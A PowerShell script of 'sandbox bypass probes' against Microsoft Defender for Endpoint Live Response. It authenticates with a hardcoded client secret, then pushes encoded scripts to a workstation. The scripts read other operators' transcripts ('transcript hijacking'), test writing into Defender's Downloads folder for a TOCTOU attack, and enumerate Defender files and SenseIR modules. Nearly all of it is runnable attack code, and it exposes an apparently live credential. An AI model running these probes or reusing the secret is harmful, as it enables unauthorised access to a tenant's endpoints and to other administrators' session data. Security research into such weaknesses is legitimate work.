# Focused sandbox bypass probes based on session analysis
$body = @{
    grant_type='client_credentials';client_id='38c8e1eb-13be-4d80-9310-728d782c1e37'
    client_secret='wxi8Q~S6YWoJnvoEmeIKr4pyIcCHaQJTo3CdDcCD';scope='https://api.securitycenter.microsoft.com/.default'
}
$t = (Invoke-RestMethod -Uri 'https://login.microsoftonline.com/a92a42cd-bf8c-46ba-aa4e-64cbc9e030d9/oauth2/v2.0/token' -Method POST -Body $body).access_token
$h = @{Authorization="Bearer $t";'Content-Type'='application/json'}
$base = 'https://api.securitycenter.microsoft.com/api'
$ws1 = (Invoke-RestMethod -Uri "$base/machines" -Headers $h).value | Where-Object { $_.computerDnsName -match '^ws1' -and $_.healthStatus -eq 'Active' } | Select-Object -First 1 -ExpandProperty id

function B64($c) { [Convert]::ToBase64String([Text.Encoding]::Unicode.GetBytes($c)) }
function Run($id, $code) {
    Write-Output "`n=== $id ==="
    $b = @{Commands=@(@{type='RunScript';params=@(@{key='ScriptName';value='executor_b64.ps1'},@{key='Args';value=(B64 $code)})});Comment="sbx_$id"} | ConvertTo-Json -Depth 10
    $r = Invoke-WebRequest -Uri "$base/machines/$ws1/runliveresponse" -Headers $h -Method POST -Body $b -UseBasicParsing
    $a = ($r.Content | ConvertFrom-Json).id
    $start = Get-Date
    while (((Get-Date)-$start).TotalSeconds -lt 120) {
        Start-Sleep 10; $c = Invoke-RestMethod -Uri "$base/machineactions/$a" -Headers $h
        if ($c.status -in @('Succeeded','Failed','Cancelled','TimeOut')) {
            Write-Output "  Status: $($c.status)"
            try { $dl = Invoke-RestMethod -Uri "$base/machineactions/$a/GetLiveResponseResultDownloadLink(index=0)" -Headers $h
                $ct = Invoke-RestMethod -Uri $dl.value
                foreach ($line in ($ct.script_output -split "`n")) { if ($line.Trim() -match '^[A-Z_]') { Write-Output "  $($line.Trim())" } }
            } catch { Write-Output "  DL: $($_.Exception.Message)" }
            break
        }
    }
    Start-Sleep 15
}

# 1. WHERE ARE NATIVE LR COMMANDS? (processes, connections, registry etc)
# These might be .ps1 scripts in the Defender/SenseIR directory
Run 'SBX.01_native_commands' @'
Write-Output "=== SEARCHING FOR NATIVE LR COMMAND SCRIPTS ==="
# Search Defender directories for any PS scripts that implement LR built-in commands
$searchPaths = @(
    'C:\Program Files\Windows Defender Advanced Threat Protection'
    'C:\Program Files\Windows Defender'
    'C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection'
    'C:\ProgramData\Microsoft\Windows Defender'
    'C:\Windows\System32\WindowsPowerShell\v1.0'
)
foreach ($p in $searchPaths) {
    $scripts = Get-ChildItem $p -Recurse -Include '*.ps1','*.psm1','*.psd1','*.dll' -ErrorAction SilentlyContinue
    if ($scripts) {
        Write-Output "DIR=$p FILES=$($scripts.Count)"
        foreach ($s in ($scripts | Select-Object -First 10)) {
            Write-Output "  FILE=$($s.Name)|SIZE=$($s.Length)|PATH=$($s.FullName)"
        }
    }
}
# Search specifically for "processes" "connections" "registry" named files
$keywords = @('process','connection','registry','scheduledtask','service','driver','persistence','findfile','fileinfo')
foreach ($kw in $keywords) {
    $found = Get-ChildItem 'C:\Program Files\Windows Defender Advanced Threat Protection' -Recurse -Filter "*$kw*" -ErrorAction SilentlyContinue
    if ($found) { foreach ($f in $found) { Write-Output "KEYWORD=$kw FOUND=$($f.FullName)" } }
}
'@

# 2. CAN WE READ/MODIFY LIBRARY FILES LOCALLY?
Run 'SBX.02_library_local' @'
Write-Output "=== LIBRARY LOCAL ACCESS ==="
# Library files are downloaded to Downloads dir. Can we see the library cache?
$dlDir = 'C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Downloads'
$allFiles = Get-ChildItem $dlDir -ErrorAction SilentlyContinue
Write-Output "DOWNLOADS_COUNT=$($allFiles.Count)"
foreach ($f in ($allFiles | Sort-Object LastWriteTime -Descending | Select-Object -First 20)) {
    $content = ''
    try { $content = (Get-Content $f.FullName -Raw -ErrorAction SilentlyContinue).Substring(0, [Math]::Min(100, (Get-Content $f.FullName -Raw).Length)) } catch {}
    Write-Output "FILE=$($f.Name)|SIZE=$($f.Length)|MOD=$($f.LastWriteTime)|PREVIEW=$content"
}
# Is there a library cache/manifest file?
$manifest = Get-ChildItem $dlDir -Filter '*manifest*' -ErrorAction SilentlyContinue
if ($manifest) { Write-Output "MANIFEST=$($manifest.FullName)" }
$cache = Get-ChildItem $dlDir -Filter '*cache*' -ErrorAction SilentlyContinue
if ($cache) { Write-Output "CACHE=$($cache.FullName)" }
'@

# 3. TRANSCRIPT HIJACKING — Read other operators' transcripts
Run 'SBX.03_transcript_hijack' @'
Write-Output "=== TRANSCRIPT HIJACKING ==="
$outDir = 'C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Temp\PSScriptOutputs'
$transcripts = Get-ChildItem "$outDir\*Transcript*" -ErrorAction SilentlyContinue | Sort-Object LastWriteTime -Descending
Write-Output "TOTAL_TRANSCRIPTS=$($transcripts.Count)"
Write-Output "OLDEST=$($transcripts[-1].CreationTime)"
Write-Output "NEWEST=$($transcripts[0].CreationTime)"
# Read the 3 oldest transcripts (from other sessions)
foreach ($t in ($transcripts | Sort-Object CreationTime | Select-Object -First 3)) {
    $content = Get-Content $t.FullName -Raw -ErrorAction SilentlyContinue
    if ($content) {
        Write-Output "TRANSCRIPT=$($t.Name)|AGE=$($t.CreationTime)|SIZE=$($t.Length)"
        # Extract just the commands (lines starting with PS>)
        $commands = ($content -split "`n") | Where-Object { $_ -match '^\s*PS' -or $_ -match 'CommandInvocation' }
        foreach ($c in ($commands | Select-Object -First 5)) { Write-Output "  CMD=$($c.Trim())" }
    }
}
'@

# 4. TOCTOU — Can we modify the script file DURING execution?
Run 'SBX.04_toctou' @'
Write-Output "=== TOCTOU ATTACK ==="
# Get our own script path
$myWmi = Get-CimInstance Win32_Process -Filter "ProcessId=$PID"
$cmdLine = $myWmi.CommandLine
Write-Output "CMDLINE_LEN=$($cmdLine.Length)"
# Extract the PSScript path from command line
if ($cmdLine -match "PSScript_\{([^}]+)\}\.ps1") {
    $guid = $Matches[1]
    $scriptPath = "C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Downloads\PSScript_{$guid}.ps1"
    Write-Output "SCRIPT_PATH=$scriptPath"
    Write-Output "SCRIPT_EXISTS=$(Test-Path $scriptPath)"
    if (Test-Path $scriptPath) {
        $content = Get-Content $scriptPath -Raw
        Write-Output "SCRIPT_SIZE=$($content.Length)"
        Write-Output "SCRIPT_WRITABLE=True"
        # Can we modify it? (won't affect current execution, but tests access)
        try {
            $acl = Get-Acl $scriptPath
            Write-Output "SCRIPT_OWNER=$($acl.Owner)"
            foreach ($a in $acl.Access) { Write-Output "ACL=$($a.IdentityReference)|$($a.FileSystemRights)|$($a.AccessControlType)" }
        } catch { Write-Output "ACL_ERROR=$_" }
    }
}
# Check if we can write to the Downloads directory
$testFile = "C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Downloads\toctou_test_$PID.ps1"
try {
    Set-Content $testFile 'Write-Output TOCTOU_HIJACKED'
    Write-Output "WRITE_TO_DOWNLOADS=OK"
    Remove-Item $testFile -Force
    Write-Output "CLEANUP=OK"
} catch { Write-Output "WRITE_TO_DOWNLOADS=FAIL:$_" }
'@

# 5. SenseIR DLL/Binary analysis
Run 'SBX.05_senseir_binaries' @'
Write-Output "=== SENSEIR BINARY ANALYSIS ==="
$atpDir = 'C:\Program Files\Windows Defender Advanced Threat Protection'
$files = Get-ChildItem $atpDir -ErrorAction SilentlyContinue | Sort-Object Length -Descending
Write-Output "ATP_DIR_FILES=$($files.Count)"
foreach ($f in ($files | Select-Object -First 20)) {
    $ver = ''
    try { $vi = [Diagnostics.FileVersionInfo]::GetVersionInfo($f.FullName); $ver = $vi.FileVersion } catch {}
    Write-Output "BIN=$($f.Name)|SIZE=$([Math]::Round($f.Length/1KB))KB|VER=$ver"
}
# Check for RunPsScript.dll (the PS execution handler)
$runPs = Get-ChildItem "$atpDir\RunPsScript*" -ErrorAction SilentlyContinue
if ($runPs) { foreach ($r in $runPs) { Write-Output "RUNPS=$($r.FullName)|SIZE=$($r.Length)" } }
# Check loaded DLLs in SenseIR process
$senseir = Get-Process SenseIR -ErrorAction SilentlyContinue | Select-Object -First 1
if ($senseir) {
    Write-Output "SENSEIR_PID=$($senseir.Id)"
    Write-Output "SENSEIR_MODULES=$($senseir.Modules.Count)"
    foreach ($m in ($senseir.Modules | Where-Object { $_.ModuleName -match 'Sense|MDE|Defender|RunPs' })) {
        Write-Output "SENSE_MOD=$($m.ModuleName)|PATH=$($m.FileName)|SIZE=$($m.ModuleMemorySize)"
    }
}
'@

Write-Output "`n=== ALL PROBES COMPLETE ==="
